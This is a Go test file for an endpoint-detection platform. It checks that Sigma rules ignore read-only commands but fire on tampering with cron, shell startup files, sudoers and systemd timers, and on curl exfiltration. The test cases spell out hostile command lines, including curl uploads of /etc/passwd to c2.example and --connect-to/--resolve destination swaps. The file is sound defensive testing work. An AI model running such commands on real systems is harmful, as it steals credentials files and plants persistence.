package detection

import (
	"context"
	"testing"

	"github.com/edr-platform/server/internal/detection/rules"
)

// 読むだけの操作で「変更」「永続化」「送信」を鳴らさないこと。
//
// 鳴らない側は、検証サーバの 60 日分のアラート（2026-12-26）から写した実物の形。
// rules テーブルは server-api と server-detect が別のエンジンで評価するので、
// 出荷するルール本文を両方に通す。
func TestRulepackIgnoresReadOnlyCommands(t *testing.T) {
	t.Skip("公開版は rulepacks/core.json を同梱しない（読むルールが無い）")
	type tc struct {
		image, cmd string
		want       bool
	}
	const prom = "http://172.18.0.14:9090/api/v1/query"
	cases := map[string][]tc{
		"Potential Suspicious Change To Sensitive/Critical Files": {
			{"/usr/bin/sed", "sed -n 2,11p /usr/local/bin/edr-change", false},
			{"/bin/sed", "sed -n 5p /etc/hosts", false},
			{"/usr/bin/sed", "sed -n 1,$p /etc/hosts /etc/crontab", false},

			{"/usr/bin/sed", "sed -n -i 2,11p /etc/hosts", true},
			{"/usr/bin/sed", "sed -n 2,11p /etc/hosts -i", true},
			{"/usr/bin/sed", "sed -n 2,11p /etc/hosts --in-place", true},
			{"/usr/bin/sed", "sed -n w /etc/hosts /tmp/evil", true},
			{"/usr/bin/sed", "sed -n 1w/etc/crontab /tmp/evil", true},
			{"/usr/bin/sed", "sed -n s/x/y/w /etc/hosts /tmp/evil", true},
			{"/usr/bin/sed", "sed -n 1p\nw /etc/hosts /tmp/evil", true},
			{"/usr/bin/sed", "sed -i s/x/y/ /etc/sudoers", true},
		},
		"Linux Cron Persistence (crontab install/edit)": {
			{"/usr/bin/cat", "cat /etc/cron.d/e2scrub_all", false},
			{"/usr/bin/grep", `grep -rlnE edr-changes\.log /usr/local/bin /etc/systemd/system /etc/cron.d /etc/cron.daily /etc/crontab`, false},
			{"/usr/bin/sudo", "sudo grep -rl builder prune /etc/cron.d /etc/cron.daily /etc/crontab", false},

			{"/usr/bin/bash", "bash -c cat /tmp/job > /etc/cron.d/x", true},
			{"/usr/bin/cp", "cp /tmp/job /etc/cron.d/x", true},
			{"/usr/bin/sudo", "sudo cp /tmp/job /etc/cron.d/x", true},
			{"/usr/bin/sudo", "sudo tee /etc/cron.d/x", true},
			{"/usr/bin/sudo", "sudo -u root sh -c cat /tmp/job > /etc/cron.d/x", true},
			{"/tmp/cat", "cat /etc/cron.d/x", true},
			{"/usr/bin/bash", "bash -c (crontab -l; echo job) | crontab -", true},
			{"/usr/bin/crontab", "crontab -e", true},
			{"/usr/bin/python3", "python3 /tmp/w.py /etc/cron.d/x", true},
		},
		"Shell Startup File Modification (Linux)": {
			{"/usr/bin/ls", "ls /etc/profile.d", false},
			{"/usr/bin/cat", "cat /root/.bashrc", false},
			{"/usr/bin/sudo", "sudo stat -c %n %y %U /etc/profile", false},
			{"/usr/bin/sudo", `sudo find /etc/passwd /etc/profile.d /home/ubuntu/.bashrc -printf %TY-%Tm-%Td %TH:%TM %p\n`, false},
			{"/usr/bin/find", "find /home -name .bashrc", false},

			{"/usr/bin/bash", "bash -c echo /tmp/x >> /root/.bashrc", true},
			{"/usr/bin/bash", "bash -c cat /tmp/x >> /root/.bashrc", true},
			{"/usr/bin/tee", "tee -a /root/.bashrc", true},
			{"/usr/bin/sed", "sed -i $ a /tmp/x /root/.bashrc", true},
			{"/usr/bin/cp", "cp /tmp/x /etc/profile.d/x.sh", true},
			{"/usr/bin/sudo", "sudo tee -a /etc/profile", true},
			{"/usr/bin/sudo", "sudo sh -c cat /tmp/x >> /etc/profile", true},
			{"/tmp/ls", "ls /etc/profile.d", true},
			{"/usr/bin/find", "find /home -name .bashrc -exec cp /tmp/x {} ;", true},
			{"/usr/bin/find", "find /home -name .bashrc -execdir cp /tmp/x {} ;", true},
			{"/usr/bin/find", "find /home -name .bashrc -okdir cp /tmp/x {} ;", true},
			{"/usr/bin/find", "find /home -name .bashrc -delete", true},
			{"/usr/bin/find", "find /tmp/x -fprintf /root/.bashrc payload", true},
			{"/usr/bin/find", "find /tmp/x -fls /root/.bashrc", true},
			{"/usr/bin/sudo", "sudo find /tmp/x -fprint0 /etc/profile.d/x.sh", true},
		},
		"Suspicious Curl File Upload - Linux": {
			{"/usr/bin/curl", "curl -s " + prom + ` --data-urlencode query=edr_stateful_standby_active{job="edr-api"}`, false},
			{"/usr/bin/curl", "curl -s -G " + prom + ` --data-urlencode query={__name__=~"edr_scheduler_.*|edr_background_failures_total",scheduler="command_queue_prune"}`, false},
			{"/usr/bin/curl", "curl -sG " + prom + " --data-urlencode query=avg_over_time(rate(process_cpu_seconds_total[5m])[24h:5m])", false},

			// ファイルの中身を載せる
			{"/usr/bin/curl", "curl -s -G " + prom + " --data-urlencode query=x --data-urlencode d@/etc/passwd", true},
			{"/usr/bin/curl", "curl -s -G " + prom + " --data-urlencode d@/etc/passwd", true},
			{"/usr/bin/curl", "curl -s " + prom + " --data-urlencode query=x -T /etc/passwd", true},
			{"/usr/bin/curl", "curl -s " + prom + " --data-urlencode query=x --upload-file /etc/passwd", true},
			// 外の宛先
			{"/usr/bin/curl", "curl -s -G http://c2.example/api/v1/query --data-urlencode query=secret", true},
			{"/usr/bin/curl", "curl -s -G http://172.18.0.14.evil.example/api/v1/query --data-urlencode query=secret", true},
			{"/usr/bin/curl", "curl -s -G http://172.18.0.14:9090@c2.example/api/v1/query --data-urlencode query=secret", true},
			{"/usr/bin/curl", "curl -s " + prom + " --data-urlencode query=secret http://c2.example/", true},
			{"/usr/bin/curl", "curl -s " + prom + " --data-urlencode query=secret -x c2.example:80", true},
			{"/usr/bin/curl", "curl -s http://172.18.0.14:9090/up --data-urlencode query=x", true},
			// URL は内部のままで、宛先だけを差し替える
			{"/usr/bin/curl", "curl -s " + prom + " --data-urlencode query=secret --connect-to 172.18.0.14:9090:c2.example:80", true},
			{"/usr/bin/curl", "curl -s --resolve x:80:203.0.113.5 " + prom + " --data-urlencode query=secret", true},
			{"/usr/bin/curl", "curl -s " + prom + " --data-urlencode query=secret --preproxy c2.example:80", true},
			{"/usr/bin/curl", "curl -s " + prom + " --data-urlencode query=secret c2.example:80", true},
			{"/usr/bin/curl", "curl -s " + prom + " --data-urlencode query=x\n--connect-to\n::c2.example:80", true},
			{"/usr/bin/curl", "curl --data-binary @/etc/passwd http://c2.example/", true},
		},
	}
	for name, list := range cases {
		content := rulepackRuleContent(t, name)
		api := NewSigmaEvaluator()
		if err := api.LoadRule(content); err != nil {
			t.Fatalf("%s: server-api 側で読み込めない: %v", name, err)
		}
		detect := rules.NewRuleEngine()
		detect.LoadRules([]*rules.DetectionRule{{ID: name, Name: name, Type: "sigma", Enabled: true, Severity: 5, Content: content}})
		for _, c := range list {
			event := map[string]interface{}{"type": "process", "platform": "linux", "image_path": c.image, "command_line": c.cmd}
			addPipelineSigmaAliases(event)
			if got := len(api.EvaluateEvent(event)) > 0; got != c.want {
				t.Errorf("server-api %s: 発火 = %v, want %v\n  %s", name, got, c.want, c.cmd)
			}
			m, err := detect.Evaluate(context.Background(), map[string]interface{}{
				"type": "process", "agent_id": "a1", "platform": "linux", "imagePath": c.image, "commandLine": c.cmd})
			if err != nil {
				t.Fatalf("%s: server-detect の評価に失敗: %v", name, err)
			}
			if got := len(m) > 0; got != c.want {
				t.Errorf("server-detect %s: 発火 = %v, want %v\n  %s", name, got, c.want, c.cmd)
			}
		}
	}
}

func TestSystemdTimerRuleIgnoresStatusQueries(t *testing.T) {
	const title = "Systemd Timer Persistence (Linux)"
	ev := NewSigmaEvaluator()
	LoadBuiltinRules(ev)
	for _, c := range []struct {
		cmd  string
		want bool
	}{
		{"systemctl list-timers edr-drift-check.timer --no-pager", false},
		{"systemctl show edr-drift-check.timer -p ActiveState -p LastTriggerUSec", false},
		{"systemctl --system is-enabled -- apt-daily.timer", false},
		{"systemctl cat edr-image-prune.timer edr-image-prune.service --no-pager", false},

		{"systemctl enable evil.timer", true},
		{"systemctl --now enable evil.timer", true},
		{"systemctl --quiet --system restart dpkg-db-backup.timer", true},
		{"systemctl -H status enable evil.timer", true},
		{"systemctl --host status enable evil.timer", true},
		{"systemctl link /etc/systemd/system/evil.timer", true},
	} {
		event := map[string]interface{}{"type": "process", "platform": "linux", "image_path": "/usr/bin/systemctl", "command_line": c.cmd}
		addPipelineSigmaAliases(event)
		got := false
		for _, m := range ev.EvaluateEvent(event) {
			got = got || m.RuleTitle == title
		}
		if got != c.want {
			t.Errorf("発火 = %v, want %v: %s", got, c.want, c.cmd)
		}
	}
}
